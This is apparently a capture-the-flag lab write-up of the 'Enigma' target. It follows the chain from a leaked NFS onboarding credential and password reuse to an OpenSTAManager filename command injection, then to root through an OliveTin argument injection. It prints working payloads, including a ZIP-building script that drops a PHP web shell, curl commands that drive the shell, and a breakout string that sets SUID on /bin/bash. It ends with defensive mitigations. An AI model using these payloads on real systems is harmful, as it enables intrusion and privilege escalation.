# Enigma

**Target:** `10.129.239.191` | **Attacker:** `10.10.17.155` | **Domain:** `enigma.htb` | **OS:** Linux (Ubuntu)

## Executive Summary

Enigma is an easy Linux target that exposes a corporate mail stack, a web support application, and an open file share. Starting with no credentials, I followed a leaked onboarding login through poor credential hygiene and a shared admin account to a shell on the web host. From there, database credentials and a weak local password led to a localhost-only administration panel and full root access.

**State:** Linux target with a mail, web, and NFS stack and no starting credentials; the scope is the user flag and the root flag. Chain shape: a publicly exported onboarding file leaks a starter credential, which is reused across two users and opens a helpdesk application; an OS command injection in the invoice-import path yields a file-based web shell; database credentials expose a bcrypt hash that cracks to a weak local password; that account reaches a localhost-only operations panel, where an unsanitized argument in a root-run action grants root.

## Background

Enigma presents an unusual mix for a corporate web host: Dovecot mail services and NFS alongside nginx. The services themselves are ordinary, and there are no starting credentials, so the interesting tell is the wildcard export on `/srv/nfs/onboarding` that hands any client a file named `New_Employee_Access.pdf`. A corporate onboarding document readable by anyone is the kind of finding that sets the tone before a single web request; I followed that file-share lead first and let the leaked content drive the rest of the enumeration.

The chain that follows is a study in small operational failures that stack: an over-permissive export, a starter password that never got rotated, a shared admin login handed to an ordinary user, a web application that shells a filename, a weak local password, and an automation panel whose password field is unfiltered and whose actions run as root.

```mermaid
flowchart TD
    A["NFS export<br/>/srv/nfs/onboarding *"] --> B["New_Employee_Access.pdf<br/>kevin : Enigma2024!"]
    B --> C["IMAPS 993<br/>sarah reuses Enigma2024!"]
    C --> D["support_001.enigma.htb<br/>admin : Ne3s4rtars78s"]
    D --> E["OpenSTAManager 2.9.8<br/>decodeP7M() filename injection"]
    E --> F["www-data web shell<br/>/files/SHELL.php"]
    F --> G["config.inc.php<br/>brollin : Fri3nds@9099"]
    G --> H["zz_users bcrypt<br/>hashcat -m 3200"]
    H --> I["su haris<br/>user.txt"]
    I --> J["OliveTin 127.0.0.1:1337<br/>db_pass argument injection"]
    J --> K["SUID /bin/bash<br/>root.txt"]
```

## Contents

1. Recon
2. NFS onboarding share
3. Mail chain and password reuse
4. OpenSTAManager P7M command injection
5. Lateral movement: DB credentials and haris
6. OliveTin argument injection to root
7. What I learned
8. Defensive Takeaways

## 1. Recon

I started with a full TCP port sweep and a targeted version scan across the mail, web, RPC, and NFS ports.

```bash
nmap --privileged -Pn -p- -T4 10.129.239.191
nmap -Pn -p22,80,110,143,993,995,111,2049 -sV 10.129.239.191
```

The port set told two stories: a corporate mail-and-web host on the surface and an NFS stack exposed underneath.

| Port         | State | Service                  | Version/Detail                          |
| ------------ | ----- | ------------------------ | --------------------------------------- |
| 22/tcp       | open  | ssh                      | OpenSSH 9.6p1 Ubuntu                    |
| 80/tcp       | open  | http                     | nginx 1.24.0; redirects to `enigma.htb` |
| 110/tcp      | open  | pop3                     | Dovecot                                 |
| 143/tcp      | open  | imap                     | Dovecot                                 |
| 993/tcp      | open  | ssl/imap                 | Dovecot                                 |
| 995/tcp      | open  | ssl/pop3                 | Dovecot                                 |
| 111/tcp      | open  | rpcbind                  | rpcbind 2-4                             |
| 2049/tcp     | open  | nfs                      | nfs\_acl                                |
| high TCP/UDP | open  | mountd, nlockmgr, status | NFS auxiliary RPC services              |

The NFS cluster is the first-class finding. Seeing rpcbind on 111, NFS on 2049, and mountd, nlockmgr, and status on high ports means there is an NFS export to enumerate; `showmount -e` is the natural first check, before touching the web app.

Port 80 is vhost-based and redirects to `enigma.htb`, so requests need the right Host header. I added the hostname to `/etc/hosts` before opening any web content.

```bash
echo "10.129.239.191 enigma.htb" | sudo tee -a /etc/hosts
curl -sI http://enigma.htb | head -n 8
```

`showmount -e 10.129.239.191` returned a wildcard export immediately.

```bash
showmount -e 10.129.239.191
```

```
Export list for 10.129.239.191:
/srv/nfs/onboarding *
```

> **Note:** HTB assigns a fresh address to each deployment, so the address above is the one this run was performed against; substitute the value shown in your own instance. The address initially handed to this attempt was filtered and did not answer ICMP, and the reachable instance with the matching Enigma fingerprint is the one every command below targets.

![NFS export listing, mounted onboarding share, and PDF credentials](../.gitbook/assets/01_nfs_showmount.png)

_Terminal: the wildcard NFS export exposes the onboarding share and its PDF credentials before any web interaction._

The wildcard export made the NFS share the entry point and postponed the web applications until the leaked document gave me a reason to open them.

## 2. NFS onboarding share

`showmount -e 10.129.239.191` listed one export available to every client:

```bash
showmount -e 10.129.239.191
```

```
Export list for 10.129.239.191:
/srv/nfs/onboarding *
```

I mounted the share and found one file, `New_Employee_Access.pdf`.

```bash
mkdir -p /tmp/nfs_enigma
sudo mount -t nfs 10.129.239.191:/srv/nfs/onboarding /tmp/nfs_enigma -o nolock
ls -la /tmp/nfs_enigma
cp /tmp/nfs_enigma/New_Employee_Access.pdf .
sudo umount /tmp/nfs_enigma
pdftotext -layout New_Employee_Access.pdf - | sed -n '1,40p'
```

```
total 8
drwxr-xr-x  2 root root 4096 Feb 19  2026 .
drwxrwxrwt 20 root root  940 Dec 27 04:33 ..
-rw-r--r--  1 root root 1751 Feb 19  2026 New_Employee_Access.pdf
```

The PDF is an onboarding letter for Kevin Mitchell in Operations, dated 2024-03-01 and provisioned by IT. Its useful content is:

| Field       | Value                       |
| ----------- | --------------------------- |
| Webmail URL | `http://mail001.enigma.htb` |
| Username    | `kevin`                     |
| Password    | `Enigma2024!`               |

The letter tells Kevin to change his password on first login, which is a detail worth remembering once the same password shows up on another account. The wildcard export is the actual vulnerability here. The leaked password is only useful because `/srv/nfs/onboarding` is readable by any client that can reach the NFS service; restricting the export to onboarding-workstation IPs would have killed this path.

![New Employee Access PDF showing kevin webmail credentials](../.gitbook/assets/02_onboarding_pdf.png)

_Browser: the onboarding PDF provides the mail URL and the starter credential for kevin._

With a username, password, and webmail URL in hand, I moved from the file share to the mail service.

## 3. Mail chain and password reuse

I mapped `mail001.enigma.htb` so the Roundcube front end would resolve.

```bash
echo "10.129.239.191 mail001.enigma.htb" | sudo tee -a /etc/hosts
```

The webmail front end is a stock Roundcube login at `http://mail001.enigma.htb`.

![Roundcube Webmail login page at mail001.enigma.htb](../.gitbook/assets/03_roundcube_login.png)

_Browser: the Roundcube login page exposed on the mail vhost._

I signed in as `kevin:Enigma2024!`. For repeatable terminal evidence I pulled the same inbox over IMAPS on 993.

```bash
openssl s_client -connect 10.129.239.191:993 -quiet <<'EOF'
a1 login kevin "Enigma2024!"
a2 select inbox
a3 fetch 1:* body[text]
a4 logout
EOF
```

Kevin's inbox holds a single message, a welcome email from `sarah@enigma.htb`.

![Kevin Roundcube inbox showing one welcome email from sarah at enigma dot htb](../.gitbook/assets/04_kevin_inbox.png)

_Browser: kevin's Roundcube inbox after the onboarding password worked._

Sarah introduces herself as the Accounts contact for onboarding and says Kevin's access details are still being finalized by IT.

![Kevin welcome email from sarah at enigma dot htb](../.gitbook/assets/05_kevin_welcome_email.png)

_Browser: the welcome email names Sarah in Accounts as kevin's onboarding contact._

The mail names Sarah and gives her address, but it includes no password; the useful finding is that the onboarding password looks like a reusable pattern. The obvious test was whether `sarah` shared Kevin's onboarding password.

```bash
openssl s_client -connect 10.129.239.191:993 -quiet <<'EOF'
a1 login sarah "Enigma2024!"
a2 select inbox
a3 fetch 1:* body[text]
a4 logout
EOF
```

That login succeeded, confirming password reuse across the two accounts. Sarah's inbox contains one message from IT Support.

![Sarah Roundcube inbox accessed with the reused kevin password](../.gitbook/assets/06_sarah_inbox.png)

_Browser: sarah's inbox opened with kevin's onboarding password, confirming reuse._

> Hi Sarah,
>
> Apologies for the delay. I have provisioned your access. Please find the details below:
>
> URL: http://support\_001.enigma.htb Username: admin Password: Ne3s4rtars78s
>
> Note: I will create a dedicated account for you shortly, for now you can use the admin account to get started.
>
> Regards, IT Support Enigma Corp

The shared admin login is the second vulnerability in the chain. IT Support says a dedicated account will come later, then hands Sarah the admin credential for the helpdesk application in the meantime.

![IT Support email to Sarah containing OpenSTAManager admin credentials](../.gitbook/assets/07_sarah_it_access_email.png)

_Browser: the IT Support email exposes the support vhost and the shared admin credentials._

I added `support_001.enigma.htb` to `/etc/hosts` and moved to the helpdesk application with the admin login.

```bash
echo "10.129.239.191 support_001.enigma.htb" | sudo tee -a /etc/hosts
```

## 4. OpenSTAManager P7M command injection

The support vhost runs OpenSTAManager, and the credentials from Sarah's mail open the admin console at `http://support_001.enigma.htb`.

```bash
curl -s -c cookies.txt -d 'username=admin&password=Ne3s4rtars78s' 'http://support_001.enigma.htb/?op=login'
curl -s -b cookies.txt 'http://support_001.enigma.htb/info.php' | grep -i -m1 version
```

The login form is the standard OpenSTAManager sign-in, and the authenticated landing page is the admin dashboard.

![OpenSTAManager login page at support\_001.enigma.htb](../.gitbook/assets/08_openstamanager_login.png)

_Browser: the OpenSTAManager login page on the support vhost._

![OpenSTAManager admin dashboard as admin](../.gitbook/assets/09_openstamanager_dashboard.png)

_Browser: the admin dashboard after signing in with the shared helpdesk credential._

The footer and the `info.php` page both report OpenSTAManager `2.9.8`.

![OpenSTAManager info page confirming version 2.9.8](../.gitbook/assets/10_openstamanager_info_version.png)

_Browser: OpenSTAManager identifies itself as version 2.9.8 on the info page._

The interesting bug sits in the electronic-invoice import path, in `decodeP7M()`. The function builds an `exec()` call around an `openssl smime` command and concatenates the uploaded `.p7m` filename into that command before it parses the XML inside the file. That ordering is the whole trick: the filename is interpreted by the shell even when the XML payload is garbage. A bogus XML document produces a parser error, while the semicolon-joined command in the filename has already run. The upload response confirmed that sequence, returning `{"id":1}` alongside a parser failure at `src/Util/XML.php` line 51: `Start tag expected, '<' not found`.

I built the archive in Python so the filename, rather than the file contents, carried the payload.

```python
import zipfile

cmd = "cd files && echo '<?php system($_GET[\"c\"]); ?>' > SHELL.php"
malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'

with zipfile.ZipFile('loot/exploit.zip', 'w') as zf:
    zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")

print("built loot/exploit.zip with filename:", malicious_filename)
```

```
built loot/exploit.zip with filename: invoice.p7m";cd files && echo '<?php system($_GET["c"]); ?>' > SHELL.php;echo ".p7m
```

The filename starts with a legitimate-looking `invoice.p7m`. The double quote after it closes the argument that `exec()` passes to `openssl smime`, the semicolon-separated `cd files && echo '<?php system($_GET["c"]); ?>' > SHELL.php` writes a web shell into the application's `files` directory, and the trailing `echo "` opens a fresh quote so the overall command string stays balanced and the `openssl` invocation still parses. The file content is irrelevant; any bogus XML inside the archive is enough to reach the parser after the filename has fired.

![Malicious P7M ZIP filename payload and archive listing](../.gitbook/assets/13_terminal_p7m_zip_payload.png)

_Terminal: the archive entry name carries the shell command, and the archive body is only a dummy P7M._

The UI path is Sales -> Sales invoices -> Importazione FE. The form posts to `/actions.php` with `op=save`, `id_module=14`, and `id_plugin=48`, and the ZIP is sent in the `blob1` file field. That module and plugin pair is the practical detail most summaries leave out, and it is what routes the upload to the electronic-invoice import handler.

![OpenSTAManager Importazione FE ZIP upload form](../.gitbook/assets/11_openstamanager_import_fe.png)

_Browser: the Importazione FE form accepts a ZIP archive under Sales invoices._

![Importazione FE form with the malicious exploit.zip selected](../.gitbook/assets/12_openstamanager_import_fe_exploit_zip.png)

_Browser: the crafted exploit.zip selected in the Importazione FE upload field._

I repeated the upload with curl using the authenticated session.

```bash
python3 loot/script.py
curl -s -c cookies.txt -d 'username=admin&password=Ne3s4rtars78s' 'http://support_001.enigma.htb/?op=login'
curl -s -b cookies.txt 'http://support_001.enigma.htb/actions.php' \
  -F 'op=save' -F 'id_module=14' -F 'id_plugin=48' \
  -F 'blob1=@loot/exploit.zip'
```

```
{"id":1}
```

The `{"id":1}` record and the XML parser error arrived together, which fits the ordering in `decodeP7M()`: the filename command ran before the malformed document failed to parse.

The web shell was immediately reachable and running as the web server user.

```bash
curl -sG 'http://support_001.enigma.htb/files/SHELL.php' --data-urlencode 'c=id'
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

That `www-data` shell became my foothold for the next filesystem and database checks.

## 5. Lateral movement: DB credentials and haris

OpenSTAManager keeps its database settings in `config.inc.php`. I read the file through the web shell.

```bash
curl -sG 'http://support_001.enigma.htb/files/SHELL.php' \
  --data-urlencode 'c=cat /var/www/html/openstamanager/config.inc.php'
```

```php
$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name = 'openstamanager';
```

Those credentials connect to the local MySQL instance. I queried the `zz_users` table for the application accounts.

```bash
curl -sG 'http://support_001.enigma.htb/files/SHELL.php' \
  --data-urlencode "c=mysql -u brollin -p'Fri3nds@9099' openstamanager -e 'SELECT username,password,email FROM zz_users;'"
```

```
username	password	email
admin	$2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu	admin@enigma.htb
haris	$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC	haris@enigma.htb
```

Both passwords are bcrypt hashes. I left `admin` alone because the application login already gave me admin access. `haris` was the row worth chasing, since `/etc/passwd` contains a matching Linux user.

```bash
curl -sG 'http://support_001.enigma.htb/files/SHELL.php' \
  --data-urlencode 'c=grep haris /etc/passwd'
```

I dropped Haris's hash into a file and ran hashcat in bcrypt mode with rockyou.

```bash
echo '$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC' > loot/haris.hash
hashcat -m 3200 loot/haris.hash /usr/share/wordlists/rockyou.txt --potfile-path loot/haris.pot
hashcat -m 3200 loot/haris.hash --show --potfile-path loot/haris.pot
```

```
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:bestfriends
```

![Hashcat bcrypt result for haris and SSH permission denied](../.gitbook/assets/15_terminal_hashcat_haris.png)

_Terminal: hashcat recovers bestfriends for haris, while SSH rejects password authentication._

SSH was the obvious next hop, and it failed. The server permits public-key authentication only for this account.

```bash
sshpass -p 'bestfriends' ssh -o StrictHostKeyChecking=no \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  haris@10.129.239.191 'id'
```

```
haris@10.129.239.191: Permission denied (publickey).
```

The password still matters because that SSH policy does not apply to local authentication. `su` checks the password against the host's own account database, so the `www-data` web shell can switch to `haris` without opening an SSH session.

```bash
curl -sG 'http://support_001.enigma.htb/files/SHELL.php' \
  --data-urlencode 'c=echo bestfriends | su - haris -c "id; cat /home/haris/user.txt"'
```

```
uid=1000(haris) gid=1000(haris) groups=1000(haris),100(users)
<USER_FLAG_REDACTED>
```

An interactive reverse shell as `www-data` would work the same way: catch the connection, then type the haris password at the console and run `su - haris`. The web shell keeps the step reproducible in a single request.

![Web shell running id as www-data then su haris and reading the user flag](../.gitbook/assets/14_terminal_webshell_haris_user_flag.png)

_Terminal: the web shell switches to haris with the cracked password and reads the user flag._

## 6. OliveTin argument injection to root

OliveTin binds `127.0.0.1:1337`, so it only answers on the host's own loopback interface. Driving it from the `www-data` web shell did not return the panel; executing the same request as `haris` did, because that account reaches the loopback listener directly.

```bash
curl -sS -G "http://support_001.enigma.htb/files/SHELL.php" \
  --data-urlencode 'c=echo bestfriends | su - haris -c "ss -tlp | grep 1337; curl -sS http://127.0.0.1:1337/ | head -12"'
```

```
LISTEN 0      4096       127.0.0.1:1337        0.0.0.0:*
<!DOCTYPE html>
<html lang = "en">
	<head>
		<meta charset = "UTF-8" />
		<meta name = "viewport" content = "width=device-width, initial-scale=1.0" />
		<title>OliveTin</title>
		...
```

The instance is OliveTin 3000.10.0, staged under `/opt/OliveTin/OliveTin-linux-amd64`.

![OliveTin 3000.10.0 Actions web UI showing the Backup Database action](../.gitbook/assets/16_olivetin_actions.png)

_Browser: the OliveTin 3000.10.0 Actions page, including the Backup Database action._

Patch-level agility matters here: this version exposes a `backup_database` action whose shell template is built by string interpolation, and the resulting command runs with the privileges of the OliveTin process.

### Config

`/etc/OliveTin/config.yaml` lists that action and the global settings that control its runtime:

```yaml
listenAddressSingleHTTPFrontend: 127.0.0.1:1337
authRequireGuestsToLogin: false
defaultPermissions:
  view: true
  exec: true
  logs: true
actions:
  - title: Backup Database
    id: backup_database
    shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
    arguments:
      - name: db_user
        type: ascii_identifier
        default: backup_svc
      - name: db_pass
        type: password
      - name: db_name
        type: ascii_identifier
        default: production
```

![OliveTin config excerpt with the backup\_database action and its argument types](../.gitbook/assets/19_terminal_olivetin_config.png)

_Terminal: the OliveTin configuration YAML showing the backup\_database action, its schema, and the defaultPermissions block._

### The argument-type gap

`ascii_identifier` arguments are sanitized to alphanumeric characters only. The `db_pass` field is typed `password`, which is not sanitized, because it has to accept arbitrary characters. The mysqldump template interpolates `db_pass` inside single quotes:

```
mysqldump -u backup_svc -p'{{ db_pass }}' production > /opt/backups/backup.sql
```

That means the value typed into the dialog lands between `'` and `'`. Anything that does not itself contain a quote stays a literal password, so the value has to close the quote first; a single quote followed by a semicolon is what turns the rest of the line into a new command.

The action's arguments are visible in the panel's own dialog.

![OliveTin Backup Database action arguments dialog with db\_user, db\_pass, and db\_name](../.gitbook/assets/17_olivetin_backup_database_dialog.png)

_Browser: the Backup Database dialog exposes db\_user, db\_pass, and db\_name as free-text fields._

Filling `db_pass` with the breakout string is the whole payload.

![OliveTin dialog with the db\_pass injection payload entered](../.gitbook/assets/18_olivetin_action_injection_payload.png)

_Browser: the breakout payload entered into the unfiltered db\_pass field._

### The request

OliveTin's REST API at `POST /api/StartAction` identifies the action by `bindingId` rather than a generic action id, and it takes the arguments as a list. The request I sent was:

```json
{"bindingId":"backup_database","arguments":[{"name":"db_user","value":"backup_svc"},{"name":"db_pass","value":"'; chmod +s /bin/bash; echo '"},{"name":"db_name","value":"production"}]}
```

It returned a tracking id:

```
{"executionTrackingId":"c45a9c10-95ea-4ae7-affb-2a36d2c08cac"}
```

After OliveTin interpolates the template, the command it runs is:

```
mysqldump -u backup_svc -p''; chmod +s /bin/bash; echo '' production > /opt/backups/backup.sql
```

Three statements joined by semicolons. The first (`mysqldump`) runs and exits, the middle (`chmod +s /bin/bash`) executes with the privileges of the OliveTin process, and the third (`echo ''`) cleans up the quoting. Because `/bin/bash` came back owned by root with the SUID bit set, the action's shell necessarily ran as root.

```bash
ls -la /bin/bash
```

```
-rwsr-sr-x 1 root root 1446024 Mar 31  2024 /bin/bash
```

Running it with the `-p` flag preserves the elevated privileges instead of dropping them:

```bash
/bin/bash -p -c "id; cat /root/root.txt"
```

```
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)
<ROOT_FLAG_REDACTED>
```

![OliveTin StartAction tracking id, SUID /bin/bash, root id, and the root flag](../.gitbook/assets/20_terminal_olivetin_root_flag.png)

_Terminal: the StartAction tracking id, the SUID /bin/bash, and the root shell reading root.txt._

**Root flag:** `<ROOT_FLAG_REDACTED>`

## 7. What I learned

A wildcard NFS export is a first-class finding, not a footnote. `/srv/nfs/onboarding` exported to `*` is the entry point that makes everything else possible; restricting the export to workstation IPs would have killed the chain.

Password reuse is not a gimmick. `Enigma2024!` on `kevin` works on `sarah` because the onboarding PDF distributes a shared starter password, and the "change on first login" instruction was never enforced. That is a real corporate operations failure, and the IT email even admits sharing an admin account while promising a dedicated one later.

The `decodeP7M()` mechanism runs `exec()` on the filename before the XML inside the `.p7m` is parsed. That ordering is why the parser error confirms execution rather than preventing it. Understanding the ordering is what makes the exploit replicable, not the payload itself.

OliveTin's filter gap is that password-type arguments are unfiltered by design, because they must accept arbitrary characters. The `db_pass` value lands inside single quotes in the mysqldump template, so breaking out requires a single quote followed by a semicolon, and the whole exploit is one argument in one action.

## 8. Defensive Takeaways

| Weakness                                                                                                                                                      | Mitigation                                                                                                                                                                                           |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Wildcard NFS export `/srv/nfs/onboarding *` exposes an onboarding document, including cleartext credentials, to any client that reaches the service           | Restrict the export to specific onboarding-workstation IPs, prefer `sec=krb5p` with authenticated NFS, export read-only where possible, and never store cleartext credentials in share content       |
| Starter password `Enigma2024!` reused on `kevin` and `sarah` and never rotated despite the "change on first login" instruction                                | Issue unique per-user credentials, force a password change on first login, and monitor for password reuse and spray patterns across accounts                                                         |
| IT Support hands an ordinary user the shared `admin` credential for the helpdesk application and promises a dedicated account "shortly"                       | Provision least-privilege accounts at onboarding, eliminate shared administrative logins for day-to-day access, and treat a shared admin credential as a reportable finding                          |
| OpenSTAManager 2.9.8 `decodeP7M()` concatenates the uploaded `.p7m` filename into an `exec()` of `openssl smime`                                              | Patch to a release that passes the filename as an argv element instead of a shell string, rename and validate uploads before use, and run the application as a low-privilege user                    |
| The web-writable `files/` directory executes PHP, so the injected shell runs as `www-data`                                                                    | Disable PHP execution in upload directories (`php_admin_flag engine off`), store uploads outside the web root, and serve them through a non-executing handler                                        |
| Database credentials sit in cleartext in `config.inc.php`, and `zz_users` stores bcrypt hashes that a weak local password defeats                             | Move secrets to a secrets manager or environment injection, constrain the database user's privileges, and enforce strong password policy with breached-password screening on Linux accounts          |
| The `haris` local password `bestfriends` is in rockyou, and publickey-only SSH does not stop a local `su`                                                     | Screen local account passwords against known-breach lists, rotate them on any exposure, and audit `su`/`sudo` transitions from service accounts                                                      |
| OliveTin 3000.10.0 interpolates the unsanitized password-type `db_pass` argument into a shell `mysqldump` command that runs as root, with guest login allowed | Avoid shell interpolation of action arguments (use argv-style execution), run OliveTin as an unprivileged service account, require authentication, and restrict which principals may execute actions |

***

_Syntropy Security Field Manual_
